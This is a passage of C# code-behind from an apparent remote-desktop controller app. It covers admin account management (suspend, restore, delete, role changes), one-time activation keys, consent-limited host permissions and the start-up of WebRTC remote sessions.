            // never fall back to an unrelated index. If the row is truly gone, collapse.
            if (_selectedUserId is Guid selectedId)
            {
                var restored = UsersList.Items.OfType<UserDto>()
                    .FirstOrDefault(item => item.Id == selectedId);
                if (restored is not null)
                {
                    UsersList.SelectedItem = restored;
                    return;
                }
            }

            _userSelectionVersion++;
            _selectedUserId = null;
            _selectedUserIndex = -1;
            AccountDetailsPanel.Visibility = Visibility.Collapsed;
            AccountsEmptyText.Visibility = Visibility.Visible;
            _adminVm.SelectedAccountHosts.Clear();
            _adminVm.SelectedAccountCreditHistory.Clear();
            SelectedUserHostsList.ItemsSource = null;
            SelectedHostDetailsText.Text = "Select a Host to inspect its details.";
            if (AdminHostActionsPanel is not null)
                AdminHostActionsPanel.Visibility = Visibility.Collapsed;
            LoadAccountPermissionEditor(null);
            return;
        }

        if (!_suppressUserSelectionPrompt
            && _selectedUserId is Guid previousUserId
            && previousUserId != u.Id
            && AccountPermissionEditor.HasTarget
            && AccountPermissionEditor.HasUnsavedChanges)
        {
            var previous = UsersList.Items.OfType<UserDto>()
                .FirstOrDefault(item => item.Id == previousUserId)
                ?? _adminVm.FilteredUsers.FirstOrDefault(item => item.Id == previousUserId);
            var previousName = previous is null
                ? "the previous account"
                : AccountIdentity.DisplayUsername(previous.Username);
            var discard = _confirmationService.Confirm(
                "Unsaved Permission Changes",
                $"Global permission changes for '{previousName}' have not been saved.\n\n" +
                "Click OK to discard them and switch accounts, or Cancel to keep editing.",
                isDestructive: true);
            if (!discard)
            {
                _suppressUserSelectionPrompt = true;
                try
                {
                    UsersList.SelectedItem = previous;
                }
                finally
                {
                    _suppressUserSelectionPrompt = false;
                }
                return;
            }
        }

        var selectionVersion = ++_userSelectionVersion;
        AccountDetailsPanel.Visibility = Visibility.Visible;
        AccountsEmptyText.Visibility = Visibility.Collapsed;
        _selectedUserId = u.Id;
        _selectedUserIndex = UsersList.SelectedIndex;
        // Never leave the previous account's Host actions visible while the
        // newly selected account's Hosts are still loading.
        SelectedUserHostsList.ItemsSource = null;
        SelectedHostDetailsText.Text = "Select a Host to inspect its details.";
        if (AdminHostActionsPanel is not null)
            AdminHostActionsPanel.Visibility = Visibility.Collapsed;
        UserActionStatusText.Text = string.Empty;
        _pendingFundingIdempotencyKey = null;
        FundAmountBox.Text = "5";

        AccountUsernameText.Text = AccountIdentity.DisplayUsername(u.Username);
        AccountEmailText.Text = u.EmailDisplay;
        AccountIdText.Text = u.AccountId;
        ApplyAccountRoleCapsule(u.RoleDisplay);
        AccountMemberSinceText.Text = DisplayTime.Format(u.CreatedAt);
        AccountPresenceStatusText.Text = "Status: loading...";
        AccountPresenceStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
        AccountLastKnownIpText.Text = $"IP: {u.LastKnownIpDisplay}";
        AccountLeonBalanceText.Text = $"\u264C {u.HostCreditBalance}";
        LoadAccountPermissionEditor(u);
        AccountWalletCard.Visibility = Visibility.Visible;

        var suspended = u.IsDisabled;
        AccountStatusText.Text = suspended ? "SUSPENDED" : "ACTIVE";
        AccountStatusBadge.Background = (Brush)FindResource(suspended ? "DangerBgBrush" : "SuccessBgBrush");
        AccountStatusBadge.BorderBrush = (Brush)FindResource(suspended ? "DangerBorderBrush" : "SuccessBorderBrush");
        AccountStatusText.Foreground = (Brush)FindResource(suspended ? "DangerBrush" : "SuccessBrush");

        var administratorTarget = AppRoles.IsAdministrator(u.Role);
        var canManageTarget = !administratorTarget || _adminVm.IsPrimaryAdministrator;
        SuspendAccountButton.Visibility = suspended ? Visibility.Collapsed : Visibility.Visible;
        SuspendAccountButton.IsEnabled = canManageTarget && !u.IsPrimaryAdministrator;
        RestoreAccountButton.Visibility = suspended ? Visibility.Visible : Visibility.Collapsed;
        RestoreAccountButton.IsEnabled = canManageTarget;
        DeleteUserButton.IsEnabled = canManageTarget && u.IsDisabled && !u.IsPrimaryAdministrator;
        ToggleAdminRoleButton.Visibility = _adminVm.IsPrimaryAdministrator && !u.IsPrimaryAdministrator
            ? Visibility.Visible
            : Visibility.Collapsed;
        ToggleAdminRoleButton.Content = administratorTarget ? "Remove Administrator" : "Make Administrator";

        try
        {
            var detail = await _adminVm.LoadControllerAccountDetailsAsync(u.Id);
            if (selectionVersion != _userSelectionVersion
                || UsersList.SelectedItem is not UserDto currentUser
                || currentUser.Id != u.Id)
            {
                return;
            }
            var acct = detail.Account;
            AccountUsernameText.Text = AccountIdentity.DisplayUsername(acct.Username);
            AccountEmailText.Text = acct.EmailDisplay;
            ApplyAccountRoleCapsule(acct.RoleDisplay);
            AccountLastKnownIpText.Text = $"IP: {acct.LastKnownIpDisplay}";
            AccountLeonBalanceText.Text = $"\u264C {acct.HostCreditBalance}";
            LoadAccountPermissionEditor(acct);
            AccountWalletCard.Visibility = Visibility.Visible;
            ApplyAccountPresence(detail.IsOnline, detail.LastOnlineAt);
            SelectedUserHostsList.ItemsSource = _adminVm.SelectedAccountHosts;
            SelectedHostDetailsText.Text = detail.Hosts.Count == 0
                ? "This account has no registered Hosts."
                : "Select a Host to inspect its details.";
            UserActionStatusText.Text = detail.IsOnline
                ? "This user is online."
                : string.Empty;
        }
        catch (Exception ex)
        {
            if (selectionVersion == _userSelectionVersion)
                UserActionStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private void SuspendAccountButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SuspendAccountButton_ClickCoreAsync(sender, e), "SuspendAccountButton_Click");

    private async Task SuspendAccountButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto u)
            return;
        if (!_confirmationService.Confirm(
                "Suspend Account",
                $"Suspend {AccountIdentity.DisplayUsername(u.Username)} ({u.EmailDisplay})?\n\nThe account will no longer be able to sign in or start new sessions. Existing sessions are revoked. Financial and audit records are retained.",
                isDestructive: true))
            return;

        try
        {
            await _adminVm.SetUserDisabledAsync(u.Id, true);
            UserActionStatusText.Text = "Account suspended.";
            await RefreshSelectedAccountAsync(u.Id);
        }
        catch (OperationCanceledException)
        {
            UserActionStatusText.Text = "Suspension cancelled.";
        }
        catch (Exception ex)
        {
            UserActionStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private void RestoreAccountButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => RestoreAccountButton_ClickCoreAsync(sender, e), "RestoreAccountButton_Click");

    private async Task RestoreAccountButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto u)
            return;
        if (!_confirmationService.Confirm(
                "Restore Account",
                $"Restore {AccountIdentity.DisplayUsername(u.Username)} ({u.EmailDisplay})?\n\nThe account will be able to sign in and connect again.",
                isDestructive: false))
            return;

        try
        {
            await _adminVm.SetUserDisabledAsync(u.Id, false);
            UserActionStatusText.Text = "Account restored.";
            await RefreshSelectedAccountAsync(u.Id);
        }
        catch (OperationCanceledException)
        {
            UserActionStatusText.Text = "Restore cancelled.";
        }
        catch (Exception ex)
        {
            UserActionStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private async Task RefreshSelectedAccountAsync(Guid userId)
    {
        await _adminVm.RefreshAllAsync();
        var updated = _adminVm.AllUsers.FirstOrDefault(x => x.Id == userId);
        if (updated is null)
        {
            AccountDetailsPanel.Visibility = Visibility.Collapsed;
            AccountsEmptyText.Visibility = Visibility.Visible;
            return;
        }
        UsersList.SelectedItem = updated;
        await _adminVm.LoadControllerAccountDetailsAsync(userId);
    }

    private void SelectedUserHostsList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (AdminHostActionsPanel is not null)
        {
            AdminHostActionsPanel.Visibility = SelectedUserHostsList.SelectedItem is DeviceDto
                ? Visibility.Visible
                : Visibility.Collapsed;
        }

        if (SelectedUserHostsList.SelectedItem is not DeviceDto host)
        {
            SelectedHostDetailsText.Text = "Select a Host to inspect its details.";
            return;
        }

        SelectedHostDetailsText.Text =
            $"Computer       : {host.DisplayName}\n" +
            $"State          : {host.ConciseStateDisplay}\n" +
            $"Operating Sys. : {host.OperatingSystem}\n" +
            $"Owner          : {host.OwnerEmailDisplay}\n" +
            $"Public IP      : {host.ObservedPublicIp ?? "-"}\n" +
            $"Last Seen      : {host.LastSeenColumnDisplay}\n" +
            $"Consent Ceiling: {host.ConsentedPermissions}";
    }

    private void ToggleAdminRoleButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ToggleAdminRoleButton_ClickCoreAsync(sender, e), "ToggleAdminRoleButton_Click");

    private async Task ToggleAdminRoleButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto u || !_adminVm.IsPrimaryAdministrator || u.IsPrimaryAdministrator)
            return;

        var administrator = AppRoles.IsAdministrator(u.Role);
        var targetRole = administrator ? AppRoles.User : AppRoles.Administrator;
        if (!_confirmationService.Confirm(
                administrator ? "Remove Administrator" : "Make Administrator",
                administrator
                    ? $"Remove Administrator access from {AccountIdentity.DisplayUsername(u.Username)} ({u.EmailDisplay})?"
                    : $"Make {AccountIdentity.DisplayUsername(u.Username)} ({u.EmailDisplay}) an Administrator?\n\nOnly the protected primary Administrator can manage Administrator roles.",
                isDestructive: administrator))
            return;

        try
        {
            await _adminVm.ChangeUserRoleAsync(u.Id, targetRole);
            UserActionStatusText.Text = administrator
                ? "Administrator access removed."
                : "Administrator access granted.";
            await RefreshSelectedAccountAsync(u.Id);
        }
        catch (OperationCanceledException)
        {
            UserActionStatusText.Text = "Role change cancelled.";
        }
        catch (Exception ex)
        {
            UserActionStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
    }

    private void DeleteUserButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => DeleteUserButton_ClickCoreAsync(sender, e), "DeleteUserButton_Click");

    private async Task DeleteUserButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _hostActionGuard.TryEnter();
        if (lease is null)
            return;

        if (UsersList.SelectedItem is not UserDto u)
            return;

        if (!_confirmationService.Confirm(
                "Delete Account",
                $"Permanently delete {AccountIdentity.DisplayUsername(u.Username)} ({u.EmailDisplay})?\nAccount ID: {u.Id}\n\nThe account is suspended. Access, sessions, and owned Host access will be revoked. Financial and audit records are retained.",
                isDestructive: true))
            return;

        DeleteUserButton.IsEnabled = false;
        UserActionStatusText.Text = "Deleting account...";
        try
        {
            var result = await _adminVm.DeleteUserAsync(u.Id, "Deleted from People & Accounts");
            UserActionStatusText.Text = $"Account {result.Email} deleted. Financial and audit records retained.";
            UsersList.SelectedItem = null;
            AccountDetailsPanel.Visibility = Visibility.Collapsed;
            AccountsEmptyText.Visibility = Visibility.Visible;
            SelectedUserHostsList.ItemsSource = null;
            if (AdminHostActionsPanel is not null)
                AdminHostActionsPanel.Visibility = Visibility.Collapsed;
            await _adminVm.RefreshAllAsync();
        }
        catch (OperationCanceledException)
        {
            UserActionStatusText.Text = "Account deletion cancelled.";
        }
        catch (Exception ex)
        {
            UserActionStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
        finally
        {
            DeleteUserButton.IsEnabled = true;
        }
    }

    private void CreateActivationKeyButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => CreateActivationKeyButton_ClickCoreAsync(sender, e), "CreateActivationKeyButton_Click");

    private async Task CreateActivationKeyButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        GenerateActivationKeyButton.IsEnabled = false;
        GenerateActivationKeyButton.Style = (Style)FindResource("PrimaryButtonStyle");
        ShowInlineFeedback(OverviewActivationKeyStatusText, "Generating a secure activation key...", InlineFeedbackKind.NoChange);
        try
        {
            var created = await _adminVm.CreateActivationKeyAsync(
                AppRoles.User,
                "Unbound User activation key",
                expiresInHours: 24,
                maxUses: 1,
                hostQuotaOverride: 0,
                initialHostCredits: 10,
                assignedEmail: null);
            GeneratedActivationKeyBox.Text = created.RawActivationKey;
            GeneratedActivationKeyBox.Visibility = Visibility.Visible;
            CopyActivationKeyButton.Visibility = Visibility.Visible;
            CopyActivationKeyButton.Content = "Copy Key";
            GenerateActivationKeyButton.Style = (Style)FindResource("SuccessButtonStyle");
            ShowInlineFeedback(OverviewActivationKeyStatusText, "Activation key generated. Copy it and give it to the new user.", InlineFeedbackKind.Success);
            _activationKeyHideTimer?.Stop();
            _activationKeyHideTimer = new DispatcherTimer { Interval = TimeSpan.FromSeconds(30) };
            _activationKeyHideTimer.Tick += (_, _) => ClearActivationKeyDisplay();
            _activationKeyHideTimer.Start();
        }
        catch (OperationCanceledException)
        {
            ShowInlineFeedback(OverviewActivationKeyStatusText, "Activation key generation cancelled.", InlineFeedbackKind.NoChange);
        }
        catch (Exception ex)
        {
            GenerateActivationKeyButton.Style = (Style)FindResource("DangerButtonStyle");
            ShowInlineFeedback(OverviewActivationKeyStatusText, UserFriendlyErrorMapper.ToFriendlyMessage(ex), InlineFeedbackKind.Error);
            _activationKeyCopiedTimer?.Stop();
            _activationKeyCopiedTimer = new DispatcherTimer { Interval = TimeSpan.FromSeconds(4) };
            _activationKeyCopiedTimer.Tick += (_, _) =>
            {
                _activationKeyCopiedTimer?.Stop();
                GenerateActivationKeyButton.Style = (Style)FindResource("SecondaryButtonStyle");
            };
            _activationKeyCopiedTimer.Start();
        }
        finally
        {
            GenerateActivationKeyButton.IsEnabled = true;
        }
    }

    private void CopyActivationKeyButton_Click(object sender, RoutedEventArgs e)
    {
        var key = GeneratedActivationKeyBox.Text?.Trim() ?? string.Empty;
        if (string.IsNullOrWhiteSpace(key))
            return;

        SafeClipboardHelper.CopySecretWithRedactedStatus(_clipboardService, key, "activation key", "ACT_****");
        GeneratedActivationKeyBox.Text = string.Empty;
        GeneratedActivationKeyBox.Visibility = Visibility.Collapsed;
        CopyActivationKeyButton.Content = "Copied";
        CopyActivationKeyButton.Style = (Style)FindResource("SuccessButtonStyle");
        ShowInlineFeedback(OverviewActivationKeyStatusText, "Copied.", InlineFeedbackKind.Copied);
        _activationKeyHideTimer?.Stop();
        _activationKeyCopiedTimer?.Stop();
        _activationKeyCopiedTimer = new DispatcherTimer { Interval = TimeSpan.FromSeconds(1.5) };
        _activationKeyCopiedTimer.Tick += (_, _) =>
        {
            _activationKeyCopiedTimer?.Stop();
            ClearActivationKeyDisplay();
        };
        _activationKeyCopiedTimer.Start();
    }

    private void OnGlobalPreviewMouseDownForActivationKey(object sender, MouseButtonEventArgs e)
    {
        if (GlobalErrorBanner.Visibility == Visibility.Visible)
            ShowTemporaryGlobalError(null);

        if (GeneratedActivationKeyBox.Visibility == Visibility.Visible || CopyActivationKeyButton.Visibility == Visibility.Visible)
        {
            if (OverviewActivationKeyCard.IsMouseOver)
                return;
            ClearActivationKeyDisplay();
        }

        if (!ServerNetworkCard.IsMouseOver && !string.IsNullOrEmpty(ServerSettingsStatusText.Text))
            ClearInlineFeedback(ServerSettingsStatusText);
    }

    private void ClearActivationKeyDisplay()
    {
        _activationKeyHideTimer?.Stop();
        _activationKeyCopiedTimer?.Stop();
        GeneratedActivationKeyBox.Text = string.Empty;
        GeneratedActivationKeyBox.Visibility = Visibility.Collapsed;
        CopyActivationKeyButton.Content = "Copy Key";
        CopyActivationKeyButton.Style = (Style)FindResource("SecondaryButtonStyle");
        CopyActivationKeyButton.Visibility = Visibility.Collapsed;
        GenerateActivationKeyButton.Style = (Style)FindResource("SecondaryButtonStyle");
        ClearInlineFeedback(OverviewActivationKeyStatusText);
    }

    private void AccountPermissionEditor_SaveRequested(object? sender, PermissionSaveRequestedEventArgs e)
        => _ = RunUiActionAsync(() => AccountPermissionEditor_SaveRequestedCoreAsync(sender, e), "AccountPermissionEditor_SaveRequested");

    private async Task AccountPermissionEditor_SaveRequestedCoreAsync(object? sender, PermissionSaveRequestedEventArgs e)
    {
        if (!_adminVm.IsAdmin)
            return;
        if (UsersList.SelectedItem is not UserDto user)
        {
            AccountPermissionEditor.ShowStatus("Select an account from the Accounts list first.", isError: true);
            return;
        }

        AccountPermissionEditor.SetSaving(true);
        try
        {
            var updated = await _sessionClient.UpdateUserPermissionCeilingAsync(user.Id, e.Permissions);
            await _adminVm.RefreshAllAsync();
            SyncSelectedUserAccount(updated.Id);
            AccountPermissionEditor.ShowStatus(
                $"Global permissions saved for {updated.UsernameDisplay}. They apply to every Host available to this account.",
                isError: false);
        }
        catch (Exception ex)
        {
            AccountPermissionEditor.ShowStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex), isError: true);
        }
        finally
        {
            AccountPermissionEditor.SetSaving(false);
        }
    }

    private void HostPermissionEditor_SaveRequested(object? sender, PermissionSaveRequestedEventArgs e)
        => _ = RunUiActionAsync(() => HostPermissionEditor_SaveRequestedCoreAsync(sender, e), "HostPermissionEditor_SaveRequested");

    private async Task HostPermissionEditor_SaveRequestedCoreAsync(object? sender, PermissionSaveRequestedEventArgs e)
    {
        if (!_adminVm.IsAdmin)
            return;
        if (DevicesList.SelectedItem is not DeviceDto device)
        {
            HostPermissionEditor.ShowStatus("Select a Host from the Host Devices list first.", isError: true);
            return;
        }

        HostPermissionEditor.SetSaving(true);
        try
        {
            var ownerId = device.OwnerUserId ?? _sessionClient.SignedInUserId;
            if (ownerId is not Guid userId || userId == Guid.Empty)
                throw new InvalidOperationException("The selected Host has no owner account.");

            await _adminVm.SavePermissionAsync(userId, device.Id, e.Permissions, e.AllowUnattended);
            await _adminVm.RefreshAllAsync();
            SyncSelectedDevice(device.Id);
            HostPermissionEditor.ShowStatus($"Host permissions saved for {device.DisplayName}.", isError: false);
        }
        catch (Exception ex)
        {
            HostPermissionEditor.ShowStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex), isError: true);
        }
        finally
        {
            HostPermissionEditor.SetSaving(false);
        }
    }

    private void LoadAccountPermissionEditor(UserDto? user, bool force = false)
    {
        if (!force && user?.Id == _accountEditorUserId && AccountPermissionEditor.HasTarget)
            return;
        _accountEditorUserId = user?.Id;
        if (user is null || !_adminVm.IsAdmin)
        {
            AccountPermissionEditor.ClearTarget("Select an account from the Accounts list to manage global permissions.");
            return;
        }

        var ceiling = DevicePermissionGroups.Normalize((DevicePermission)user.PermissionCeiling);
        AccountPermissionEditor.ShowTarget(
            $"{user.UsernameDisplay}",
            $"Admin permissions for {user.EmailDisplay}",
            ceiling,
            DevicePermissionBundles.All,
            allowUnattended: false,
            canEdit: true,
            showUnattended: false);
    }

    private void LoadHostPermissionEditor(DeviceDto? device, bool force = false)
    {
        if (!force && device?.Id == _hostEditorDeviceId && HostPermissionEditor.HasTarget)
            return;
        _hostEditorDeviceId = device?.Id;
        if (device is null)
        {
            HostPermissionEditor.ClearTarget("Select a Host from the Host Devices list to manage its permissions.");
            return;
        }

        var ownerId = device.OwnerUserId ?? _sessionClient.SignedInUserId;
        var owner = ownerId is Guid id ? _adminVm.AllUsers.FirstOrDefault(u => u.Id == id) : null;
        var grant = ownerId is Guid ownerGuid
            ? _adminVm.PermissionViews.FirstOrDefault(p => p.UserId == ownerGuid && p.DeviceId == device.Id)
            : null;
        var globalCeiling = owner is null
            ? DevicePermissionBundles.All
            : UserPermissionPolicy.Effective(owner.PermissionCeiling, owner.PermissionSelection);
        // Two-layer ceiling: the invitation consent captured at enrolment is a hard
        // upper bound for this Host. A feature that was OFF in the invitation can never
        // be enabled later from Host Devices, even by an administrator.
        var effectiveCeiling = DevicePermissionGroups.Normalize(
            globalCeiling & device.ConsentedPermissions);
        var permissions = grant?.Permissions
            ?? (device.EffectivePermissions != DevicePermission.None
                ? device.EffectivePermissions
                : device.ConsentedPermissions);
        var canEdit = _adminVm.IsAdmin;

        HostPermissionEditor.ShowTarget(
            device.DisplayName,
            effectiveCeiling == globalCeiling
                ? "Changes to these permissions apply to this Host only."
                : "Limited by this Host's invitation consent. Features not enabled on the invitation are locked.",
            permissions,
            effectiveCeiling,
            allowUnattended: grant?.AllowUnattendedAccess ?? device.ConsentedUnattendedAccess,
            canEdit: canEdit,
            showUnattended: true,
            invitationCeiling: device.ConsentedPermissions);
    }

    private void SyncSelectedUserAccount(Guid userId)
    {
        var user = _adminVm.AllUsers.FirstOrDefault(u => u.Id == userId);
        if (user is not null)
            LoadAccountPermissionEditor(user, force: true);
    }

    private void SyncSelectedDevice(Guid deviceId)
    {
        var device = _adminVm.AllDevices.FirstOrDefault(d => d.Id == deviceId);
        if (device is not null)
            LoadHostPermissionEditor(device, force: true);
    }

    private async Task<bool> StartRemoteSessionAsync(DeviceDto selected, bool navigateToRemoteScreen = true)
    {
        if (_activeSessionId is not null)
        {
            if (_activeRemoteHost?.Id == selected.Id && navigateToRemoteScreen)
            {
                NavigateToSection(AdminNavSection.LeoAccess);
                return true;
            }
            SetActivityStatus("Disconnect the active Host before connecting another computer.");
            return false;
        }

        if (!await _connectGate.WaitAsync(0))
        {
            SetActivityStatus("A connection is already starting. Wait for it to finish.");
            return false;
        }

        Guid? createdSessionId = null;
        try
        {
            _activeHostDisplayName = selected.DisplayName;
            _activeRemoteHost = selected;
            SyncRemoteScreenHostSelection(selected);
            ConnectionHostIpText.Text = $"Host IP: {HostAddressForDisplay(selected.ObservedPublicIp, selected.ReportedPrivateIp, selected)}";
            _loopbackSession = IsLoopbackHost(selected);
            if (_loopbackSession)
            {
                _controlMode = ControlMode.Shared;
                _privacyScreenEnabled = false;
                _preferredControlMode = ControlMode.Shared;
                _preferredPrivacyScreenEnabled = false;
                SetControlModeSelection(ControlMode.Shared);
                SetPrivacySelection(false);
            }
            _loopbackAudioPlaybackMuted = false;
            _loopbackAudioUserOverride = false;
            _hasRenderedWebRtcFrame = false;
            _hostLockedDuringConnect = false;
            _hostLockedDetail = null;
            _lastWebRtcFrameUtc = DateTime.MinValue;
            _lastRenderedFrameUtc = DateTime.MinValue;
            _previewFallbackActive = false;
            _videoResumeSinceUtc = DateTime.MinValue;
            Interlocked.Exchange(ref _pendingMoveSeq, 0);
            Interlocked.Exchange(ref _lastMoveSentSeq, 0);
            _lastMouseMoveSentTicks = 0;
            _videoRenderer.ClearSession();
            _lastHostCursor = null;
            HideRemoteCursor();
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.Connecting, _activeHostDisplayName));
            ResetDiagnosticsHud("Authorising session...");
            if (navigateToRemoteScreen)
            {
                // Every Connect entry point opens the Remote Screen immediately while the
                // session is being authorised so the user sees the same connecting surface.
                if (_adminVm.CurrentSection != AdminNavSection.LeoAccess)
                    NavigateToSection(AdminNavSection.LeoAccess);
                RemoteScreenConnectButton.IsEnabled = false;
                RemoteScreenConnectButton.Content = "Connecting...";
            }

            var compat = VersionCompatibilityHelper.Evaluate(GetCurrentAppVersion(), selected.AppVersion);
            if (!compat.IsCompatible)
            {
                var failure = compat.WarningMessage ?? "Host version is incompatible with this Controller.";
                SetActivityStatus(failure);
                UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                    FriendlyConnectionState.ConnectionFailed,
                    _activeHostDisplayName,
                    failure));
                return false;
            }

            var (session, detail) = await ConnectToDeviceWithUpdateRetryAsync(selected);
            ConnectionHostIpText.Text = $"Host IP: {HostAddressForDisplay(session.HostPublicIp, session.HostPrivateIp, selected)}";
            _overlayToolbarOffset = default;
            createdSessionId = session.Id;
            _activeSessionId = session.Id;
            _hostUnavailable = false;
            _adminVm.ActiveRemoteScreenDeviceId = selected.Id;
            if (!string.IsNullOrWhiteSpace(session.AccessReductionMessage))
                ShowTopNotification(session.AccessReductionMessage!, TopNotificationKind.Info, autoDismiss: true);
            _remoteControlActive = false;
            _autoInputPointerInside = false;
            _autoInputStartTask = null;
            _autoInputBlocked = false;
            // Shared/Exclusive begin after the Host confirms the lease. View Only is a
            // Controller-side mode and can be restored immediately from the saved preference.
            _controlMode = _preferredControlMode == ControlMode.ViewOnly
                ? ControlMode.ViewOnly
                : ControlMode.Shared;
            _autoInputBlocked = _controlMode == ControlMode.ViewOnly;
            // Never mark Privacy Mode active until the connected Host confirms activation.
            _privacyScreenEnabled = false;
            SetControlModeSelection(_controlMode);
            SetPrivacySelection(false);
            _shortcutMonitor?.SetExclusiveMode(false);
            _shortcutMonitor?.SetEnabled(true);
            var liveHost = _adminVm.AllDevices.FirstOrDefault(d => d.Id == selected.Id) ?? selected;
            SetHostLockedUi(liveHost.IsInteractiveSessionLocked);
            _ = RefreshActiveHostLockStateAsync();
            _remoteAudioEnabled = !_loopbackSession
                && _sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.AudioAccess);
            _lastInputDiag = null;
            _lastCaptureDiag = null;
            _lastHostCursor = null;
            HideRemoteCursor();
            _remoteVideoSurfaceInitialized = false;
            _videoRenderer.BeginSession(session.Id);
            UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.WaitingForOtherComputer, _activeHostDisplayName));
            SetActivityStatus(compat.UpdateRecommended && !string.IsNullOrWhiteSpace(compat.WarningMessage)
                ? $"{UserFriendlyErrorMapper.ToFriendlyMessage(detail)} ({compat.WarningMessage})"
                : UserFriendlyErrorMapper.ToFriendlyMessage(detail));

            await _sessionClient.StartWebRtcMediaSessionAsync(session.Id);
            if (_loopbackSession)
            {
                // Host and Controller are on the same PC: start audio playback muted by default to avoid
                // acoustic speaker-to-mic feedback, while keeping the Audio toggle available to test playback.
                _remoteAudioEnabled = false;
                _loopbackAudioPlaybackMuted = true;
                _sessionClient.ActiveWebRtcSession?.SetAudioPlaybackEnabled(false);
                try
                {
                    await _sessionClient.SetRemoteAudioEnabledAsync(session.Id, enabled: false, _remoteControlActive, _controlMode, _privacyScreenEnabled);
                }
                catch
                {
                    // Best-effort: local playback is already muted.
                }

                UpdateSessionControlButtons(isConnected: true, _sessionClient.ActiveSessionPermissions);
                SetActivityStatus("Loopback test mode: Host and Controller connected through the real pipeline. Toggle Audio to test speaker playback; Ctrl+Shift+Alt+Esc emergency-releases input & display.");
            }
            else if (_sessionClient.ActiveSessionPermissions.HasFlag(DevicePermission.AudioAccess))
            {
                // Publish the audio state immediately after media negotiation. The Host used
                // to start its capture only after the first policy heartbeat, which could be
                // seconds (or an idle pointer) later. This makes sound live on connect.
                try
                {
                    await _sessionClient.SetRemoteAudioEnabledAsync(
                        session.Id,
                        _remoteAudioEnabled,
                        _remoteControlActive,
                        _controlMode,
                        _privacyScreenEnabled);
                }
                catch
                {
                    // The media track still starts; the next heartbeat will retry.
                }
            }

            if (navigateToRemoteScreen)
            {
                // Navigate first so the Remote Video image is visible while the first
                // WebRTC or Host preview frame is rendered. All Connect entry points then
                // take the user to the same Remote Screen page.
                if (_adminVm.CurrentSection != AdminNavSection.LeoAccess)
                    NavigateToSection(AdminNavSection.LeoAccess);
                var connected = await WaitForRemoteConnectionAsync(session.Id, TimeSpan.FromSeconds(20));
                if (!connected)
                {
                    var hostLabel = string.IsNullOrWhiteSpace(_activeHostDisplayName)
                        ? "the Host computer"
                        : _activeHostDisplayName;
                    var failure = _hostLockedDuringConnect
                        ? $"The Host is locked. Waiting for the Windows lock-screen feed from {hostLabel}; use Unlock to sign in."
                        : "The Host did not confirm a live screen connection. Connect was not completed.";
                    SetActivityStatus(failure);
                    UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(
                        FriendlyConnectionState.ConnectionFailed,
                        _activeHostDisplayName,
                        failure));
                    await StopRemoteControlAsync(sendReleaseAll: false, "Connection not confirmed");
                    _shortcutMonitor?.SetEnabled(false);
                    _activeSessionId = null;
                    _adminVm.ActiveRemoteScreenDeviceId = null;
                    _videoRenderer.ClearSession();
                    UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
                    try { await _sessionClient.TerminateSessionAsync(session.Id); } catch { }
                    UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
                    return false;
                }
            }

            if (_preferredPrivacyScreenEnabled)
            {
                await ApplyPrivacyAsync(requested: true);
            }

            UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
            return true;
        }
        catch (Exception ex)
        {
            var friendly = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            SetActivityStatus(friendly);
            UpdateFriendlyConnectionBanner(ConnectionStatusTranslator.FromPhase(FriendlyConnectionState.ConnectionFailed, _activeHostDisplayName, friendly));
            _shortcutMonitor?.SetEnabled(false);

            // A session created by POST /api/sessions must not survive a failed WebRTC
            // startup. Otherwise the Host stays InSession and the session lingers until
            // the backend's five-minute signalling timeout.
            if (createdSessionId is Guid failedSessionId)
            {
                try { await _sessionClient.TerminateSessionAsync(failedSessionId); } catch { }
            }

            _activeSessionId = null;
            _adminVm.ActiveRemoteScreenDeviceId = null;
            _videoRenderer.ClearSession();
            UpdateSessionControlButtons(isConnected: false, DevicePermission.None);
            ResetDiagnosticsHud("WebRTC startup failed");
            UpdateHostConnectionButton(DevicesList?.SelectedItem as DeviceDto);
            return false;
        }
        finally
        {
            _connectGate.Release();
            UpdateRemoteScreenConnectButton();
        }
    }

    private async Task<(SessionDto Session, string RelayDetail)> ConnectToDeviceWithUpdateRetryAsync(DeviceDto selected)
    {
        const int attempts = 12;
        for (var attempt = 1; ; attempt++)
        {
            try
            {
                return await _sessionClient.ConnectToDeviceAsync(
                    selected,
                    unattended: selected.UnattendedAccessEnabled,
                    localTest: _loopbackSession,
                    localMachineHardwareId: _loopbackSession ? WindowsAclSecurity.GetHashedMachineHardwareId() : null);
            }
            catch (InvalidOperationException ex) when (attempt < attempts && IsHostUpdatingOrReconnecting(ex.Message))
            {
                SetActivityStatus($"{selected.DisplayName} is updating or reconnecting; retrying ({attempt}/{attempts - 1})...");
